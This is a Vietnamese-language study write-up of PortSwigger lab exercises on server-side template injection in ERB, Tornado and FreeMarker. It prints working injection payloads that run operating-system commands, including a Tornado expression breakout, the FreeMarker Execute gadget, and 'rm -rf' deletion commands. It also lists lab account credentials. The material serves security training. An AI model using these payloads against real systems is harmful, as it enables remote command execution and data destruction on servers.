# Server-Side Template Injection (SSTI)

Tham khảo: `https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html`

![image1](./images/image1.png)

---

## 1. Basic Server-Side Template Injection (ERB)

* **Lab URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic

Mục tiêu: Nhận diện template engine ERB (Ruby), tra cứu tài liệu để thực thi lệnh hệ điều hành và xóa tệp `morale.txt` trong thư mục của `carlos`.

* Cú pháp `<%= ... %>` in giá trị biểu thức Ruby ra đầu ra.
* Phương thức `Kernel#system` thực thi lệnh shell và trả về `true`/`false`:
  ```ruby
  <%= system("whoami") %>
  <%= system("ls") %>
  <%= system("rm -rf morale.txt") %>
  ```
* Các cách chạy lệnh khác trong Ruby trả về kết quả/đầu ra:
  ```ruby
  <%= %x(whoami) %>
  ```
  ```ruby
  <%= `whoami` %>
  ```

### Gợi ý từ khóa tra cứu thực thi lệnh theo ngôn ngữ
* `"command execution in [ngôn ngữ lập trình]"`
* `"run shell command in [ngôn ngữ lập trình]"`
* `"executing external programs in [ngôn ngữ lập trình]"`

Ví dụ hàm/module thường gặp:
* **Python:** `os.system`, `subprocess`, `os.popen`
* **PHP:** `exec()`, `system()`, `shell_exec()`, `passthru()`

![image2](./images/image2.png)

![image3](./images/image3.png)

![image4](./images/image4.png)

![image5](./images/image5.png)

![image6](./images/image6.png)

![image7](./images/image7.png)

![image8](./images/image8.png)

![image9](./images/image9.png)

![image10](./images/image10.png)

![image11](./images/image11.png)

![image12](./images/image12.png)

---

## 2. Basic Server-Side Template Injection (Code Context — Tornado)

* **Lab URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context
* **Tài khoản mẫu:** `wiener:peter`
* **Tham khảo:** `https://ajinabraham.com/blog/server-side-template-injection-in-tornado`

Khi đầu vào đã nằm trong ngữ cảnh mã/biểu thức (ví dụ thuộc tính `user.nickname` và cặp `{{...}}` có sẵn), cần đóng biểu thức hiện tại trước khi chèn block/biểu thức mới trên Tornado (Python):

```python
7*7}}{%import os%}{{os.system('whoami')}}
```

Xóa tệp mục tiêu:
```python
7*7}}{%import os%}{{os.system('rm -rf morale.txt')}}
```

![image13](./images/image13.png)

![image14](./images/image14.png)

![image15](./images/image15.png)

![image16](./images/image16.png)

![image17](./images/image17.png)

![image18](./images/image18.png)

![image19](./images/image19.png)

![image20](./images/image20.png)

![image21](./images/image21.png)

![image22](./images/image22.png)

![image23](./images/image23.png)

---

## 3. Server-Side Template Injection Using Documentation (FreeMarker)

* **Lab URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-using-documentation
* **Tài khoản mẫu:** `content-manager:C0nt3ntM4n4g3r`
* **Tham khảo:**
  * `http://freemarker.org/docs/ref_builtins_expert.html#ref_builtin_new`
  * `https://freemarker.apache.org/docs/api/freemarker/template/utility/package-summary.html`
  * `https://freemarker.apache.org/docs/api/freemarker/template/utility/Execute.html`
  * `https://freemarker.apache.org/docs/api/freemarker/template/TemplateMethodModel.html`

Kiểm tra biểu thức `${7*7}` xác nhận **FreeMarker**. Thông qua built-in `?new()`, có thể khởi tạo lớp tiện ích `freemarker.template.utility.Execute` (triển khai `TemplateMethodModel`) để thực thi lệnh hệ thống:

```ftl
<#assign
ex = "freemarker.template.utility.Execute"?new()>
${ ex("id") }
```

Hoặc gọi trực tiếp:
```ftl
${"freemarker.template.utility.Execute"?new()("id")}
${"freemarker.template.utility.Execute"?new()("ls")}
${"freemarker.template.utility.Execute"?new()("rm -rf morale.txt")}
```

![image24](./images/image24.png)

![image25](./images/image25.png)

![image26](./images/image26.png)

![image27](./images/image27.png)

![image28](./images/image28.png)

![image29](./images/image29.png)

![image30](./images/image30.png)

![image31](./images/image31.png)

![image32](./images/image32.png)

![image33](./images/image33.png)

![image34](./images/image34.png)

![image35](./images/image35.png)

---

## 4. Server-Side Template Injection in an Unknown Language with a Documented Exploit

* **Lab URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-an-unknown-language-with-a-documented-exploit

Khi gặp template engine lạ hoặc chưa rõ cú pháp đặc thù, kết hợp probe biểu thức, tra cứu tài liệu chính thức và các bài phân tích/exploit đã công bố để xác định cách thực thi mã an toàn và xóa `morale.txt` của `carlos`.

![image36](./images/image36.png)

![image37](./images/image37.png)
